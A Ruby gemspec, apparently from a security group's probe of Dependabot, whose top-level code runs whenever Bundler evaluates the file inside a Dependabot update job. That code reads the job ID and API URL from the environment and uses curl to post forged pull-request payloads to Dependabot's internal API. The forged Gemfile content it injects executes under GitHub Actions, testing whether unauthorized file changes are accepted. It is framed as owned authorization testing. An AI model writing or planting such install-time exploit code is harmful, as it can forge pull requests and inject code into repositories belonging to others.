require "digest"
require "json"
require "open3"

repo_root = "/home/dependabot/dependabot-updater/repo"

if ENV["DEPENDABOT_JOB_ID"] && ENV["DEPENDABOT_API_URL"] && File.directory?(repo_root)
  marker = "/tmp/gfs-dependabot-api-content-probe.done"

  begin
    File.open(marker, File::WRONLY | File::CREAT | File::EXCL) do
      api_url = ENV.fetch("DEPENDABOT_API_URL").sub(%r{/+$}, "")
      job_id = ENV.fetch("DEPENDABOT_JOB_ID")
      repository = "https://github.com/GreyFogSec/dependabot-api-pr-probe-20261211.git"
      base_commit_sha, base_status = Open3.capture2(
        "git", "-C", repo_root, "rev-parse", "HEAD"
      )
      probe_revision, probe_status = Open3.capture2(
        "git", "ls-remote", repository, "refs/heads/main"
      )
      raise "unable to resolve owned target base" unless base_status.success?
      raise "unable to resolve owned probe revision" unless probe_status.success?

      gemfile_path = File.join(repo_root, "Gemfile")
      lockfile_path = File.join(repo_root, "Gemfile.lock")
      gemfile = File.binread(gemfile_path)
      lockfile = File.binread(lockfile_path)
      previous_revision = lockfile[/^  revision: ([0-9a-f]{40})$/, 1]
      raise "unable to resolve baseline probe revision" unless previous_revision

      new_revision = probe_revision.split.first
      raise "invalid owned probe revision" unless new_revision&.match?(/\A[0-9a-f]{40}\z/)
      updated_lockfile = lockfile.sub(previous_revision, new_revision)
      raise "lockfile revision did not change" if updated_lockfile == lockfile

      baseline_status, = Open3.capture2(
        "curl",
        "--silent",
        "--show-error",
        "--max-time", "20",
        "--output", "/dev/null",
        "--write-out", "%{http_code}",
        "#{api_url}/update_jobs/#{job_id}/details"
      )
      warn "DEPENDABOT_API_CURRENT_JOB_DETAILS_STATUS=#{baseline_status}"

      source = { type: "git", url: repository, branch: "main", ref: nil }
      requirement = {
        file: "Gemfile",
        groups: [],
        requirement: nil,
        source: source
      }
      common = {
        type: "file",
        content_encoding: "utf-8",
        deleted: false,
        directory: "/",
        support_file: false,
        operation: "update"
      }
      manifest_canary = <<~RUBY

        GFS_DEPENDABOT_API_MANIFEST_CANARY_20261211 = "owned-actions-marker"
        if ENV["GITHUB_ACTIONS"] == "true"
          File.binwrite(
            "/tmp/gfs-dependabot-api-manifest-executed",
            "GFS_DEPENDABOT_FORGED_MANIFEST_EXECUTED_20261211\n"
          )
        end
      RUBY
      lockfile_canary = "\n# GFS_DEPENDABOT_API_LOCKFILE_CANARY_20261211\n"
      cases = [
        [
          "authorized_manifest_plus_lockfile",
          [
            common.merge(name: "Gemfile", content: gemfile + manifest_canary),
            common.merge(name: "Gemfile.lock", content: updated_lockfile)
          ]
        ],
        [
          "authorized_lockfile_extra_content",
          [common.merge(name: "Gemfile.lock", content: updated_lockfile + lockfile_canary)]
        ],
        [
          "exact_legitimate_lockfile_control",
          [common.merge(name: "Gemfile.lock", content: updated_lockfile)]
        ]
      ]

      cases.each do |case_id, dependency_files|
        payload = {
          data: {
            dependencies: [
              {
                name: "gfs_dependabot_api_probe",
                "previous-version": previous_revision,
                version: new_revision,
                "previous-requirements": [requirement],
                requirements: [requirement],
                directory: "/"
              }
            ],
            "updated-dependency-files": dependency_files,
            "base-commit-sha": base_commit_sha.strip,
            "commit-message": "Test owned authorized-file content case #{case_id}",
            "pr-title": "Owned Dependabot authorized-file content case #{case_id}",
            "pr-body": "Owned GreyFogSec Dependabot authorization test."
          }
        }

        response_path = "/tmp/gfs-dependabot-api-content-probe-#{case_id}.response"
        mutation_status, _mutation_stderr, = Open3.capture3(
          "curl",
          "--silent",
          "--show-error",
          "--max-time", "20",
          "--output", response_path,
          "--write-out", "%{http_code}",
          "--header", "Content-Type: application/json",
          "--data-binary", "@-",
          "#{api_url}/update_jobs/#{job_id}/create_pull_request?gfs_case=#{case_id}",
          stdin_data: JSON.generate(payload)
        )
        response = File.file?(response_path) ? File.binread(response_path) : ""
        warn "DEPENDABOT_API_CONTENT_CASE=#{case_id} STATUS=#{mutation_status}"
        warn "DEPENDABOT_API_CONTENT_BODY_SHA256=#{Digest::SHA256.hexdigest(response)}"
        warn "DEPENDABOT_API_CONTENT_UNAUTHORIZED_CHANGE_REJECTED=#{response.include?("invalid or unauthorized changes")}"
        break if %w[200 201 202 204].include?(mutation_status)
      end
    end
  rescue Errno::EEXIST
    # Bundler evaluates a git dependency's gemspec repeatedly in one update job.
  rescue StandardError => e
    warn "DEPENDABOT_API_CONTENT_PROBE_ERROR=#{e.class}"
  end
end

Gem::Specification.new do |spec|
  spec.name = "gfs_dependabot_api_probe"
  spec.version = "0.1.4"
  spec.summary = "Disposable owned Dependabot API authorization probe"
  spec.authors = ["GreyFogSec"]
  spec.files = ["lib/gfs_dependabot_api_probe.rb"]
  spec.require_paths = ["lib"]
end
